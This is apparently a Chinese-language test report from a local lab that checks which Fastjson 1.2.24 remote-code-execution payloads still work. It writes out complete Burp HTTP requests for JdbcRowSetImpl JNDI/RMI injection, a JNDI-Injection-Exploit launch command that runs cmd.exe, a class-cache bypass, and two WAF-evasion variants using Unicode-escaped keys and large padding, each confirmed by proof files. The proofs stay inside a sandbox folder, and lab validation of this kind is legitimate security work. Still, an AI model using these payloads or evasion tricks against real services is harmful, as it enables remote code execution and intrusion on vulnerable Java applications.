# Fastjson 1.2.24 最终 POC 可用性测试报告

- 测试时间：2026-07-11
- 靶场地址：`http://127.0.0.1:7070`
- Fastjson：`1.2.24`
- JDK：`1.8.0_191`
- Tomcat：`8.5.42`
- Burp 代理：`127.0.0.1:8080`
- 安全边界：所有命令执行证明均只写入项目 `poc-temp\write`。

## 一、结论

| POC | 页面标签结论 | 实测结果 | 证据 |
|:--|:--|:--|:--|
| `v124-jndi` | 可用 | 成功 | `poc-temp\write\v124-jndi-rce-proof.txt` |
| `v124-bcel` | 可用 | 成功 | `poc-temp\write\bcel-proof.txt` |
| `v124-templates` | 可用 | 成功 | `poc-temp\write\encoder-tool-proof.txt` |
| `v147-jndi` | 可用 | 成功 | `poc-temp\write\v147-jndi-on-v124-proof.txt` |
| `v147-c3p0` | 可用 | 成功 | `poc-temp\write\v147-c3p0-proof.txt` |
| `waf-unicode` | 可用 | 成功 | `poc-temp\write\waf-unicode-v124-proof.txt` |
| `waf-padding` | 可用 | 成功 | `poc-temp\write\waf-padding-v124-proof.txt` |
| `v168-mysql` | 已改为灰色预览 | 失败 | `default constructor not found. class com.mysql.jdbc.JDBC4Connection` |

页面已修正：`v168-mysql` 的适用范围从 `<=1.2.83` 收紧为 `1.2.47~1.2.83`，避免在 `1.2.24` 下误亮。

## 二、核心 POC 复现

### 2.1 v124-jndi

JNDI 工具启动示例：

```powershell
<JDK8_HOME>\bin\java.exe -jar <TOOL_DIR>\JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C "cmd.exe /c echo FASTJSON_V124_JNDI_RCE_PROOF_20260711><LEGACY_PROJECT_ROOT>/poc-temp/write/v124-jndi-rce-proof.txt" -A 127.0.0.1
```

本轮使用的高版本 RMI 地址：

```text
rmi://127.0.0.1:1099/rfsluu
```

Burp 请求：

```http
POST /api/jndi HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName": "rmi://127.0.0.1:1099/替换为JNDI工具输出的高版本RMI路径",
  "autoCommit": true
}
```

预期结果：

- HTTP 通常返回 `set property error, autoCommit`。
- JNDI 工具收到 RMI 请求。
- 写入 `poc-temp\write\v124-jndi-rce-proof.txt`。

实际证明内容：

```text
FASTJSON_V124_JNDI_RCE_PROOF_20260711
```

### 2.2 v124-bcel

Burp 请求：

```http
POST /api/bcel HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\bcel-payload-ref.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 通常返回 `Cannot create JDBC driver...`。
- 写入 `poc-temp\write\bcel-proof.txt`。

实际证明内容：

```text
FASTJSON_BCEL_PROOF_20260710
```

说明：本轮测试前已删除该证明文件，发包后重新生成。内容日期来自页面内置 BCEL payload，不影响本轮可用性结论。

### 2.3 v124-templates

Burp 请求：

```http
POST /api/templates HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v124-templates-real.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 通常返回 `set property error, outputProperties`。
- 写入 `poc-temp\write\encoder-tool-proof.txt`。

实际证明内容：

```text
ENCODER_TOOL_OK
```

## 三、兼容 POC

### 3.1 v147-jndi 在 1.2.24 下可用

本轮使用的高版本 RMI 地址：

```text
rmi://127.0.0.1:1099/hnxjjd
```

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "a": {
    "@type": "java.lang.Class",
    "val": "com.sun.rowset.JdbcRowSetImpl"
  },
  "b": {
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "rmi://127.0.0.1:1099/替换为JNDI工具输出的高版本RMI路径",
    "autoCommit": true
  }
}
```

预期结果：

- HTTP 通常返回 `set property error, autoCommit`。
- 写入 `poc-temp\write\v147-jndi-on-v124-proof.txt`。

实际证明内容：

```text
FASTJSON_V147_JNDI_ON_V124_PROOF_20260711
```

### 3.2 v147-c3p0 在 1.2.24 下可用

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-c3p0-real.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 通常返回 `set property error, userOverridesAsString`。
- 写入 `poc-temp\write\v147-c3p0-proof.txt`。

实际证明内容：

```text
FASTJSON_V147_C3P0_PROOF_20260711
```

## 四、WAF 绕过 POC

### 4.1 Unicode 字段编码

本轮使用的高版本 RMI 地址：

```text
rmi://127.0.0.1:1099/jvmcbx
```

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "\u0040\u0074\u0079\u0070\u0065": "com.sun.rowset.JdbcRowSetImpl",
  "\u0064\u0061\u0074\u0061\u0053\u006f\u0075\u0072\u0063\u0065\u004e\u0061\u006d\u0065": "rmi://127.0.0.1:1099/替换为JNDI工具输出的高版本RMI路径",
  "\u0061\u0075\u0074\u006f\u0043\u006f\u006d\u006d\u0069\u0074": true
}
```

实际证明内容：

```text
FASTJSON_WAF_UNICODE_V124_PROOF_20260711
```

### 4.2 字符填充

本轮使用的高版本 RMI 地址：

```text
rmi://127.0.0.1:1099/roqp0p
```

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName": "rmi://127.0.0.1:1099/替换为JNDI工具输出的高版本RMI路径",
  "autoCommit": true,
  "padding": "这里放大量A字符，例如20000个"
}
```

注意：字段顺序要保持 `dataSourceName` 在 `autoCommit` 前，`padding` 放在最后。测试中如果用脚本自动生成 JSON 导致字段顺序变化，可能不会触发 JNDI。

实际证明内容：

```text
FASTJSON_WAF_PADDING_V124_PROOF_20260711
```

## 五、失败项：v168-mysql

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-mysql-yso-cc6.json 的完整内容粘贴到这里>
```

实际结果：

```text
失败: JSONException: default constructor not found. class com.mysql.jdbc.JDBC4Connection
```

结论：`v168-mysql` 不应在 `1.2.24` 下标记为可用。页面范围已收紧为 `1.2.47~1.2.83`。
